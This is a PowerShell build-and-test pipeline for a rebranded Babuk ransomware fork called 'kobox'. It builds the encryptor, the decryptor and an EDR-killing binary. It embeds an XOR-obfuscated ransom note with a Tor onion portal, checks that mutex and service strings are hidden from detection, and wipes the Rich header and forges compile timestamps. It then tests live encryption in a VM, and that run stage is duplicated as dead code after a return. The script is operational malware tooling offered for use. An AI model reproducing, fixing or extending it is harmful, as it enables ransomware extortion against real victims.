param(
  [ValidateSet('build','run')][string]$Stage = 'build',
  [string]$Onion = '',
  [string]$Artifacts = 'C:\Ransomwares\builds',
  [string]$Target = 'C:\test',
  [switch]$AllowShares,
  [switch]$Force
)
$ErrorActionPreference = 'Stop'
$R = $PSScriptRoot
$KOB_B = Join-Path $PSScriptRoot 'builds\host'
$KOB_I = 'C:\Ransomwares\dev\identity.txt'

$utf8 = New-Object Text.UTF8Encoding $false

if ($env:KOB_BUILT -eq '1' -and -not $Force) { return }; $env:KOB_BUILT = '1'
if ($Stage -eq 'build') {
  if (-not (Test-Path "$R\.git") -and -not (Test-Path "$R\offline-bin\git.cmd")) { throw "repo missing: $R" }
  $br = (git -C $R rev-parse --abbrev-ref HEAD).Trim()
  if ($br -ne 'rebrand') { throw "branch '$br', want rebrand" }
  if (git -C $R status --porcelain) { throw 'tree dirty - commit or stash first' }

  $installed = @(Get-ChildItem 'C:\Program Files\Microsoft Visual Studio\*\*\VC\Auxiliary\Build\Microsoft.VCToolsVersion.v1*.default.txt' -EA SilentlyContinue |
    ForEach-Object { if ($_.Name -match '\.(v1\d+)\.') { $Matches[1] } } | Sort-Object -Unique -Descending)
  if ($installed.Count -eq 0) { throw 'no MSVC toolset installed' }
  $cur = (Select-String -Path "$R\windows\Babyk\Babyk.vcxproj" -Pattern '<PlatformToolset>(v1\d+)</PlatformToolset>' |
    Select-Object -First 1).Matches.Groups[1].Value
  $have = $installed -contains $cur
  $ts = if ($cur -and $have) { $cur } else { $installed[0] }
  Write-Host "toolset: $ts (project says '$cur', installed: $($installed -join ','))" -ForegroundColor Cyan

  if ($true) {
    foreach ($p in @("$R\windows\Babyk\Babyk.vcxproj","$R\windows\Decryptor\Decryptor.vcxproj","$R\windows\builder\builder.vcxproj")) {
      if (-not (Test-Path $p)) { continue }
      $t = [IO.File]::ReadAllText($p)
      $n = ([regex]::Matches($t,'<PlatformToolset>v1\d+</PlatformToolset>')).Count
      if ($n -lt 1) { throw "no toolset in $p" }
      $new = [regex]::Replace($t,'<PlatformToolset>v1\d+</PlatformToolset>',"<PlatformToolset>$ts</PlatformToolset>"); if ($new -ne $t) { [IO.File]::WriteAllText($p,$new,$utf8) }
      if ($new -eq $t) { Write-Host "  $(Split-Path $p -Leaf) already $ts" -ForegroundColor DarkGray } else { Write-Host "  retargeted $n config(s) in $(Split-Path $p -Leaf)" }
    }
  }

  $Dsrc = "$R\windows\Decryptor\entry.cpp"
  if (-not (Select-String -Path $Dsrc -Pattern 'bool confined' -Quiet)) { throw 'decryptor not confined - apply p1 first' }
  $t = [IO.File]::ReadAllText($Dsrc)
  if ($t -match 'fileSize\.QuadPart\s*>\s*\(LONGLONG\)') {
    $t = $t -replace 'fileSize\.QuadPart\s*>\s*(\(LONGLONG\)\s*sizeof\(BABUK_FILEMETA\))', 'fileSize.QuadPart >= $1'
    [IO.File]::WriteAllText($Dsrc,$t,$utf8); Write-Host '  gate > -> >='
  } else { Write-Host '  gate already >=' -ForegroundColor DarkGray }

  $N = "$R\windows\builder\note.txt"
  if ($Onion) {
    if ($Onion -notmatch '^[a-z2-7]{56}$') { throw "onion bad: '$Onion'" }
    $t = [IO.File]::ReadAllText($N) -replace 'PORTAL-ADDRESS-HERE', "http://$Onion.onion"
    [IO.File]::WriteAllText($N,$t,$utf8); Write-Host '  onion set'
  } else { Write-Host '  no -Onion, note keeps placeholder' -ForegroundColor Yellow }
  $nbSrc = "$R\windows\builder\note.txt"
  if (-not (Test-Path $nbSrc)) { throw 'note.txt missing' }
  $nb = [IO.File]::ReadAllBytes($nbSrc)
  if ($nb.Length -gt 8192) { throw 'note.txt over 8192 bytes' }
  $sb = New-Object Text.StringBuilder
  [void]$sb.Append("#define NOTE_LEN $($nb.Length)`r`n")
  [void]$sb.Append("static const unsigned char ransom_note[NOTE_LEN + 1] = {")
  for ($i = 0; $i -lt $nb.Length; $i++) { if ($i % 16 -eq 0) { [void]$sb.Append("`r`n  ") }; [void]$sb.Append(('0x{0:X2},' -f ($nb[$i] -bxor ((0xC5 + $i * 29) -band 0xFF)))) }
  [void]$sb.Append("`r`n  0x00`r`n};`r`n")
  foreach ($hd in @("$R\windows\Babyk\note_blob.h","$R\windows\Decryptor\note_blob.h")) { [IO.File]::WriteAllText($hd, $sb.ToString(), $utf8) }
  Write-Host "  note: $($nb.Length) bytes -> note_blob.h" -ForegroundColor DarkGray

  $vs = 'C:\Program Files (x86)\Microsoft Visual Studio\Installer\vswhere.exe'
  $msb = $null
  if (Test-Path $vs) { $msb = (& $vs -latest -products * -find 'MSBuild\**\Bin\MSBuild.exe' | Select-Object -First 1) }
  if (-not $msb) { $msb = @(
    'C:\Program Files\Microsoft Visual Studio\2022\Community\MSBuild\Current\Bin\MSBuild.exe',
    'C:\Program Files\Microsoft Visual Studio\2022\Professional\MSBuild\Current\Bin\MSBuild.exe',
    'C:\Program Files\Microsoft Visual Studio\2022\Enterprise\MSBuild\Current\Bin\MSBuild.exe') | Where-Object { Test-Path $_ } | Select-Object -First 1 }
  if (-not $msb) { throw 'MSBuild not found' }

  $common = @('/p:Configuration=Release','/p:Platform=x64',"/p:PlatformToolset=$ts",'/m','/v:minimal','/nologo')

  & $msb "$R\windows\builder\builder.vcxproj" @common
  if ($LASTEXITCODE) { throw 'builder build failed' }
  Write-Host '  rebuilt builder.exe' -ForegroundColor Green

  function Build([string]$proj,[string]$exe,[string]$stub) {
    $before = $null
    & $msb $proj @common
    if ($LASTEXITCODE) { throw "build failed: $(Split-Path $proj -Leaf)" }
    if (-not (Test-Path $exe)) { throw "no exe: $exe" }
    $eh = (Get-FileHash $exe -Algorithm SHA256).Hash; if ((Test-Path $stub) -and ((Get-FileHash $stub -Algorithm SHA256).Hash -eq $eh)) { Write-Host "  current $(Split-Path $stub -Leaf)" } else { Copy-Item $exe $stub -Force }
    $after = (Get-FileHash $stub -Algorithm SHA256).Hash
    if ($after -ne $eh) { throw "stub mismatch: $(Split-Path $stub -Leaf)" }
    Write-Host "  ok $(Split-Path $stub -Leaf) $($after.Substring(0,16))"
  }

  Remove-Item "$R\windows\builder\e_win.bin","$R\windows\builder\d_win.bin" -Force -EA 0
  Build "$R\windows\Babyk\Babyk.vcxproj" "$R\windows\Babyk\x64\Release\e.exe" "$R\windows\builder\e_win.bin"
  Build "$R\windows\Decryptor\Decryptor.vcxproj" "$R\windows\Decryptor\x64\Release\d.exe" "$R\windows\builder\d_win.bin"
  Build "$R\windows\EdrKill\EdrKill.vcxproj" "$R\windows\EdrKill\x64\Release\k.exe" "$R\windows\builder\k_win.bin"

  function Has([byte[]]$hay,[byte[]]$needle) {
    $lim = $hay.Length - $needle.Length
    for ($i=0; $i -le $lim; $i++) {
      $ok = $true
      for ($j=0; $j -lt $needle.Length; $j++) { if ($hay[$i+$j] -ne $needle[$j]) { $ok=$false; break } }
      if ($ok) { return $true }
    }
    $false
  }
  $wPepe  = [Text.Encoding]::Unicode.GetBytes('.kobox')
  $wBabyk = [Text.Encoding]::Unicode.GetBytes('.babyk')
  $wExt = [byte[]](0x17,0,0x2B,0,0x28,0,0x2C,0,0x3A,0,0x24,0)
  $aMut   = [Text.Encoding]::ASCII.GetBytes((Get-Content $KOB_I)[0])
  $aSvc   = [Text.Encoding]::Unicode.GetBytes((Get-Content $KOB_I)[1])
  $aOld   = [Text.Encoding]::ASCII.GetBytes('HaveSexWith')
  function Sect($bb,$nm){
    $ds=[BitConverter]::ToInt32($bb,0x3C); $ns=[BitConverter]::ToUInt16($bb,$ds+6); $so=[BitConverter]::ToUInt16($bb,$ds+20)
    $st=$ds+24+$so
    for($i=0;$i -lt $ns;$i++){ $o=$st+40*$i; if(([Text.Encoding]::ASCII.GetString($bb,$o,8).TrimEnd([char]0)) -eq $nm){ $r=[BitConverter]::ToInt32($bb,$o+20); $z=[BitConverter]::ToInt32($bb,$o+16); return $bb[$r..($r+$z-1)] } }
    throw "no section $nm"
  }
  foreach ($f in @("$R\windows\builder\e_win.bin","$R\windows\builder\d_win.bin")) {
    $b = [IO.File]::ReadAllBytes($f); $n = Split-Path $f -Leaf
    if (-not (Has $b $wPepe))  { throw "$n missing .kobox" }
    $tx = Sect $b '.text'
    if (Has $tx $wBabyk)        { throw "$n still contains .babyk" }
    if (Has $tx $aMut)          { throw "$n mutex not encrypted" }
    if (Has $tx $aSvc)          { throw "$n service name not encrypted" }
    if (Has $tx $aOld)          { throw "$n still contains old mutex" }
    Write-Host "  verified $n" -ForegroundColor Green
  }

  git -C $R add -A
  git -C $R --no-pager diff --cached --stat
  git -C $R commit -q -m "build: refresh stubs" 
  git -C $R push -q origin rebrand
  Write-Host 'pushed' -ForegroundColor Green

  if (Test-Path $KOB_B) { Remove-Item $KOB_B -Recurse -Force }
  New-Item -ItemType Directory -Force $KOB_B | Out-Null
  Push-Location "$R\windows\builder"
  "`r`n" | &  '.\x64\Release\builder.exe' $KOB_B
  Pop-Location
  Copy-Item "$R\windows\builder\k_win.bin" "$KOB_B\k_win.exe" -Force
foreach ($f in @("$KOB_B\e_win.exe","$KOB_B\d_win.exe","$KOB_B\ks.curve25519")) {
    if (-not (Test-Path $f)) { throw "builder produced no $f" }
    if ($f -like '*.exe') { $hb=[IO.File]::ReadAllBytes($f); if (Has $hb $wPepe) { throw "$f extension still plaintext" }; if (-not (Has $hb $wExt)) { throw "$f extension not encrypted" } }
    $mk=[Text.Encoding]::ASCII.GetBytes('curvpattern')
    if ($f -like '*d_win.exe') {
      $sb=[IO.File]::ReadAllBytes("$R\windows\builder\d_win.bin"); $db=[IO.File]::ReadAllBytes("$KOB_B\d_win.exe"); $mo=-1
      for ($x=0; $x -le $sb.Length-11; $x++) { $ok=$true; for ($y=0; $y -lt 11; $y++) { if ($sb[$x+$y] -ne $mk[$y]) { $ok=$false; break } }; if ($ok) { $mo=$x; break } }
      if ($mo -lt 0) { throw 'curvpattern missing in d_win.bin' }
      $same=$true; $zero=$true
      for ($y=0; $y -lt 11; $y++) { if ($db[$mo+$y] -ne $mk[$y]) { $same=$false; break } }
      for ($y=0; $y -lt 32; $y++) { if ($db[$mo+$y] -ne 0) { $zero=$false; break } }
      if ($same) { throw 'd_win.exe still holds the placeholder - private key not substituted' }
      if ($zero) { throw 'd_win.exe key area is all zeros' }
      Write-Host '  private key substituted' -ForegroundColor DarkGray
    }
    elseif ($f -like '*e_win.exe') {
      $sb=[IO.File]::ReadAllBytes("$R\windows\builder\e_win.bin"); $db=[IO.File]::ReadAllBytes("$KOB_B\e_win.exe"); $mo=-1
      for ($x=0; $x -le $sb.Length-11; $x++) { $ok=$true; for ($y=0; $y -lt 11; $y++) { if ($sb[$x+$y] -ne $mk[$y]) { $ok=$false; break } }; if ($ok) { $mo=$x; break } }
      if ($mo -lt 0) { throw 'curvpattern missing in e_win.bin' }
      $ph=$true; for ($y=0; $y -lt 11; $y++) { if ($db[$mo+$y] -ne $mk[$y]) { $ph=$false; break } }
      if ($ph) { throw 'e_win.exe still holds the placeholder - public key not substituted' }
      $kb=[IO.File]::ReadAllBytes("$KOB_B\kp.curve25519"); $bad=0
      for ($y=0; $y -lt 32; $y++) { if ($db[$mo+$y] -ne $kb[$y]) { $bad++ } }
      if ($bad -gt 0) { throw "e_win.exe public key mismatch ($bad of 32 bytes)" }
      Write-Host '  public key substituted' -ForegroundColor DarkGray
    }
  }
  Write-Host ''
  function Harden($hp){
    $b=[IO.File]::ReadAllBytes($hp); $e=[BitConverter]::ToInt32($b,0x3C)
    $rich=-1; for($i=0x80;$i -lt $e-4;$i++){ if($b[$i] -eq 0x52 -and $b[$i+1] -eq 0x69 -and $b[$i+2] -eq 0x63 -and $b[$i+3] -eq 0x68){ $rich=$i; break } }
    if($rich -gt 0){ for($i=0x80;$i -lt $rich+8;$i++){ $b[$i]=0 } }
    [BitConverter]::GetBytes([uint32]([DateTimeOffset]::Parse('2024-11-12T09:14:00Z').ToUnixTimeSeconds())).CopyTo($b,$e+8)
    [IO.File]::WriteAllBytes($hp,$b)
  }
  foreach($hf in @("$KOB_B\e_win.exe","$KOB_B\d_win.exe")){ if(Test-Path $hf){ Harden $hf } }
  $stamp = Get-Date -Format 'yyyyMMdd-HHmmss'
  $arch = Join-Path $R "archive\build-$stamp"
  New-Item $arch -ItemType Directory -Force | Out-Null
  foreach ($kf in @('e_win.exe','d_win.exe','k_win.exe','kp.curve25519','ks.curve25519')) { $s = Join-Path $KOB_B $kf; if (Test-Path $s) { Copy-Item $s $arch -Force } }
  if (Test-Path "$R\windows\builder\note.txt") { Copy-Item "$R\windows\builder\note.txt" $arch -Force }
  $man = @(); $man += "commit: $(git -C $R rev-parse HEAD)"; $man += "branch: $(git -C $R rev-parse --abbrev-ref HEAD)"; $man += "built:  $stamp"; $man += ""
  Get-ChildItem $arch -File | ForEach-Object { $man += "$((Get-FileHash $_.FullName -Algorithm SHA256).Hash)  $($_.Name)  $($_.Length)" }
  $man += ""; $man += "RECOVER: run d_win.exe from this folder with -paths=<folder>. It holds the matching private key. Never delete this folder."
  $man | Set-Content (Join-Path $arch 'MANIFEST.txt') -Encoding ASCII
  Write-Host "archived: $arch" -ForegroundColor Cyan
  Get-ChildItem "$R\archive" -Directory | Sort-Object Name -Descending | Select-Object -Skip 30 | Remove-Item -Recurse -Force -EA 0
  Get-ChildItem "$R\archive" -Directory | Sort-Object Name -Descending | Select-Object -Skip 30 | Remove-Item -Recurse -Force -EA 0
    New-Item $Artifacts -ItemType Directory -Force|Out-Null;Get-ChildItem $Artifacts -Filter *.exe -EA 0|Remove-Item -Force;foreach ($f in @('e_win.exe','d_win.exe')) { $s=Join-Path $KOB_B $f; if (Test-Path $s) { $h=(Get-FileHash $s -Algorithm SHA256).Hash.Substring(0,8); Copy-Item $s (Join-Path $Artifacts ($f -replace '\.exe$',".$h.exe")) -Force } };Write-Host "artifacts ready: $KOB_B -> $Artifacts" -ForegroundColor Cyan
  Write-Host 'snapshot the VM, copy that folder in as C:\vm-build, run -Stage run there' -ForegroundColor Cyan
  return
}

if ($env:KOB_RUN -eq '1') { exit 0 }; $env:KOB_RUN = '1'
$cs = Get-CimInstance Win32_ComputerSystem
$isVm = "$($cs.Manufacturer) $($cs.Model)" -match 'Virtual|VMware|Hyper-V|VirtualBox|QEMU|KVM|Parallels|Xen|Bochs'
if (-not $isVm -and -not $Force) { throw "NOT a VM ($($cs.Manufacturer) / $($cs.Model)). Use -Force to risk the host." }
Write-Host "host: $($cs.Manufacturer) $($cs.Model)" -ForegroundColor $(if($isVm){'Green'}else{'Red'})
if ($Target -like '\\*') { throw "target is UNC: $Target" }
if (-not $AllowShares) {
  $sh = Get-PSDrive -PSProvider FileSystem | Where-Object { $_.DisplayRoot -like '\\*' }
  if ($sh) { Write-Host "mapped shares: $($sh.Name -join ',')" -ForegroundColor Yellow }
}
if (Test-Path $Target) { Remove-Item $Target -Recurse -Force }
New-Item -ItemType Directory -Path $Target,"$Target\sub" -Force | Out-Null

$E = Join-Path $Artifacts 'e_win.exe'; $DX = Join-Path $Artifacts 'd_win.exe'
foreach ($f in @($E,$DX,(Join-Path $Artifacts 'ks.curve25519'))) { if (-not (Test-Path $f)) { throw "missing $f" } }

$rnd = [Random]::new(1337)
function Mk([string]$p,[int]$n){ $b=New-Object byte[] $n; $rnd.NextBytes($b); [IO.File]::WriteAllBytes($p,$b) }
Mk "$Target\a.txt" 5; Mk "$Target\b.docx" 1000; Mk "$Target\c.jpg" 5242880
Mk "$Target\d.bin" 26214400; Mk "$Target\empty.dat" 0; Mk "$Target\e.exe" 2048
Mk "$Target\sp ace & unicode.txt" 777; Mk "$Target\sub\nested.pdf" 4242

$man = @{}
Get-ChildItem $Target -Recurse -File | ForEach-Object { $man[$_.FullName] = (Get-FileHash $_.FullName -Algorithm SHA256).Hash }

$pE = Start-Process -FilePath $E -ArgumentList "-paths=$Target","-noinj","-nodelay" -Wait -PassThru; $LASTEXITCODE = $pE.ExitCode
$prev = -1; $n = 0; for ($w = 0; $w -lt 120; $w++) { Start-Sleep 1; $n = (Get-ChildItem $Target -Recurse -File -Filter *.kobox*).Count; if ($n -eq $prev -and $n -ge 7) { break }; $prev = $n }
$n = (Get-ChildItem $Target -Recurse -File -Filter *.kobox*).Count
if ($n -eq 0) { throw "encryptor did nothing (exit $LASTEXITCODE)" }
Write-Host "encrypted $n" -ForegroundColor Cyan

$leak = @()
Get-ChildItem 'C:\' -Directory -Force -EA SilentlyContinue |
  Where-Object { $_.FullName -notin @($Target,'C:\Windows','C:\Program Files','C:\Program Files (x86)') } |
  ForEach-Object { $leak += @(Get-ChildItem $_.FullName -Recurse -File -Filter *.kobox* -Force -EA SilentlyContinue) }
if ($leak) { Write-Host "ESCAPED target: $($leak.Count) files" -ForegroundColor Red; $leak | Select-Object -First 10 -Expand FullName | ForEach-Object { Write-Host "  $_" -ForegroundColor Red } }
else { Write-Host 'contained' -ForegroundColor Green }

$bad = 0
foreach ($k in $man.Keys) {
  if ($k -like '*.exe') { if (Test-Path "$k.kobox*") { Write-Host "HARD: exe encrypted $k"; $bad++ } }
  elseif (-not (Test-Path "$k.kobox*")) { Write-Host "HARD: not encrypted $k"; $bad++ }
}
foreach ($dir in @($Target,"$Target\sub")) { if (-not (Test-Path (Join-Path $dir 'SECURITY_NOTICE.txt'))) { Write-Host "HARD: no note in $dir"; $bad++ } }

Write-Host '== decrypt, click OK twice ==' -ForegroundColor Yellow
for ($w=0; $w -lt 60; $w++) { try { $mm=[System.Threading.Mutex]::OpenExisting((Get-Content $KOB_I)[0]); $mm.Dispose(); Start-Sleep -Milliseconds 500 } catch { break } }; $pD = Start-Process -FilePath $DX -ArgumentList "-paths=$Target" -Wait -PassThru; $LASTEXITCODE = $pD.ExitCode
$prev = -1; for ($w = 0; $w -lt 120; $w++) { Start-Sleep 1; if ((Get-ChildItem $Target -Recurse -File -Filter *.kobox*).Count -eq 0) { break } }

foreach ($k in $man.Keys) {
  if (-not (Test-Path $k)) { Write-Host "HARD: name not restored $k"; $bad++; continue }
  if ((Get-FileHash $k -Algorithm SHA256).Hash -ne $man[$k]) { Write-Host "HARD: content $k"; $bad++ }
}
if (Get-ChildItem $Target -Recurse -File -Filter *.kobox*) { Write-Host 'HARD: leftover .kobox'; $bad++ }
Write-Host "RESULT: $bad hard failures" -ForegroundColor $(if($bad){'Red'}else{'Green'})
Get-ChildItem $Target -Recurse | Select-Object -Expand FullName
return

if ($env:KOB_RUN -eq '1') { exit 0 }; $env:KOB_RUN = '1'
$cs = Get-CimInstance Win32_ComputerSystem
$isVm = "$($cs.Manufacturer) $($cs.Model)" -match 'Virtual|VMware|Hyper-V|VirtualBox|QEMU|KVM|Parallels|Xen|Bochs'
if (-not $isVm -and -not $Force) { throw "NOT a VM ($($cs.Manufacturer) / $($cs.Model)). Use -Force to risk the host." }
Write-Host "host: $($cs.Manufacturer) $($cs.Model)" -ForegroundColor $(if($isVm){'Green'}else{'Red'})
if ($Target -like '\\*') { throw "target is UNC: $Target" }
if (-not $AllowShares) {
  $sh = Get-PSDrive -PSProvider FileSystem | Where-Object { $_.DisplayRoot -like '\\*' }
  if ($sh) { Write-Host "mapped shares: $($sh.Name -join ',')" -ForegroundColor Yellow }
}
if (Test-Path $Target) { Remove-Item $Target -Recurse -Force }
New-Item -ItemType Directory -Path $Target,"$Target\sub" -Force | Out-Null

$E = Join-Path $Artifacts 'e_win.exe'; $DX = Join-Path $Artifacts 'd_win.exe'
foreach ($f in @($E,$DX,(Join-Path $Artifacts 'ks.curve25519'))) { if (-not (Test-Path $f)) { throw "missing $f" } }

$rnd = [Random]::new(1337)
function Mk([string]$p,[int]$n){ $b=New-Object byte[] $n; $rnd.NextBytes($b); [IO.File]::WriteAllBytes($p,$b) }
Mk "$Target\a.txt" 5; Mk "$Target\b.docx" 1000; Mk "$Target\c.jpg" 5242880
Mk "$Target\d.bin" 26214400; Mk "$Target\empty.dat" 0; Mk "$Target\e.exe" 2048
Mk "$Target\sp ace & unicode.txt" 777; Mk "$Target\sub\nested.pdf" 4242

$man = @{}
Get-ChildItem $Target -Recurse -File | ForEach-Object { $man[$_.FullName] = (Get-FileHash $_.FullName -Algorithm SHA256).Hash }

$pE = Start-Process -FilePath $E -ArgumentList "-paths=$Target","-noinj","-nodelay" -Wait -PassThru; $LASTEXITCODE = $pE.ExitCode
$prev = -1; $n = 0; for ($w = 0; $w -lt 120; $w++) { Start-Sleep 1; $n = (Get-ChildItem $Target -Recurse -File -Filter *.kobox*).Count; if ($n -eq $prev -and $n -ge 7) { break }; $prev = $n }
$n = (Get-ChildItem $Target -Recurse -File -Filter *.kobox*).Count
if ($n -eq 0) { throw "encryptor did nothing (exit $LASTEXITCODE)" }
Write-Host "encrypted $n" -ForegroundColor Cyan

$leak = @()
Get-ChildItem 'C:\' -Directory -Force -EA SilentlyContinue |
  Where-Object { $_.FullName -notin @($Target,'C:\Windows','C:\Program Files','C:\Program Files (x86)') } |
  ForEach-Object { $leak += @(Get-ChildItem $_.FullName -Recurse -File -Filter *.kobox* -Force -EA SilentlyContinue) }
if ($leak) { Write-Host "ESCAPED target: $($leak.Count) files" -ForegroundColor Red; $leak | Select-Object -First 10 -Expand FullName | ForEach-Object { Write-Host "  $_" -ForegroundColor Red } }
else { Write-Host 'contained' -ForegroundColor Green }

$bad = 0
foreach ($k in $man.Keys) {
  if ($k -like '*.exe') { if (Test-Path "$k.kobox*") { Write-Host "HARD: exe encrypted $k"; $bad++ } }
  elseif (-not (Test-Path "$k.kobox*")) { Write-Host "HARD: not encrypted $k"; $bad++ }
}
foreach ($dir in @($Target,"$Target\sub")) { if (-not (Test-Path (Join-Path $dir 'SECURITY_NOTICE.txt'))) { Write-Host "HARD: no note in $dir"; $bad++ } }

Write-Host '== decrypt, click OK twice ==' -ForegroundColor Yellow
for ($w=0; $w -lt 60; $w++) { try { $mm=[System.Threading.Mutex]::OpenExisting((Get-Content $KOB_I)[0]); $mm.Dispose(); Start-Sleep -Milliseconds 500 } catch { break } }; $pD = Start-Process -FilePath $DX -ArgumentList "-paths=$Target" -Wait -PassThru; $LASTEXITCODE = $pD.ExitCode
$prev = -1; for ($w = 0; $w -lt 120; $w++) { Start-Sleep 1; if ((Get-ChildItem $Target -Recurse -File -Filter *.kobox*).Count -eq 0) { break } }

foreach ($k in $man.Keys) {
  if (-not (Test-Path $k)) { Write-Host "HARD: name not restored $k"; $bad++; continue }
  if ((Get-FileHash $k -Algorithm SHA256).Hash -ne $man[$k]) { Write-Host "HARD: content $k"; $bad++ }
}
if (Get-ChildItem $Target -Recurse -File -Filter *.kobox*) { Write-Host 'HARD: leftover .kobox'; $bad++ }
Write-Host "RESULT: $bad hard failures" -ForegroundColor $(if($bad){'Red'}else{'Green'})
Get-ChildItem $Target -Recurse | Select-Object -Expand FullName
